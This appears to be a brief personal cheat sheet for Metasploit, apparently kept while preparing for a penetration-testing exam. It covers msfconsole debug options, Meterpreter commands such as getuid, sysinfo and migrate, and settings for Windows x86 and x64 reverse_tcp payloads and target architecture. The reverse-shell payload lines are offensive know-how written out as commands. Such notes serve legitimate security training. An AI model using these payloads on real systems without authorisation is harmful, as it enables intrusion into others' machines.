## Note
* Not allow in exam

Enable debug in msfconsole
* set VERBOSE true
* set DBGTRACE true

In session,
* getuid => can only run if get admin
* sysinfo => Check if x64 and if meterpreter is x64

Set Payload
* x86 (default): set payload windows/meterpreter/reverse_tcp
* x64: set payload windows/x64/meterpreter/reverse_tcp

Migrate to x64 process
* In meterpreter session, `migrate [id]`

Show target
* show targets

Set target architecture
* x86: set target 0
* x64: set target 1
